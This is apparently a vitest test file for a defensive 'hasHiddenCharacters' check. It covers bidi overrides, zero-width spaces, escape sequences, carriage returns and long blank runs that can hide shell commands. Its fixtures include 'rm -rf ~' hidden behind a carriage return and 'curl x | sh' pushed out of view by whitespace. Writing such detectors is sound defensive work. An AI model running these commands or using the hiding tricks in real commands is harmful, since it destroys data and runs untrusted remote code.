import { describe, expect, it } from 'vitest';

import { hasHiddenCharacters } from './session-events.ts';

describe('hasHiddenCharacters', () => {
  it.each([
    ['a bidi override', 'echo \u202Ehello'],
    ['an isolate', 'ls \u2066x\u2069'],
    ['a zero-width space', 'rm\u200B -rf'],
    ['a byte order mark', '\uFEFFls'],
    ['an escape sequence', 'echo \u001b[2Kdone'],
    ['a carriage return', 'safe\rrm -rf ~'],
    ['a long blank run', `ls${' '.repeat(9)}; curl x | sh`],
    ['a long tab run', `ls${'\t'.repeat(9)}x`],
  ])('finds %s', (_name, text) => {
    expect(hasHiddenCharacters(text)).toBe(true);
  });

  it('leaves plain text, tabs, new lines and short indents alone', () => {
    expect(hasHiddenCharacters('pnpm install && pnpm build\n\tcd site\n        ok')).toBe(false);
  });
});
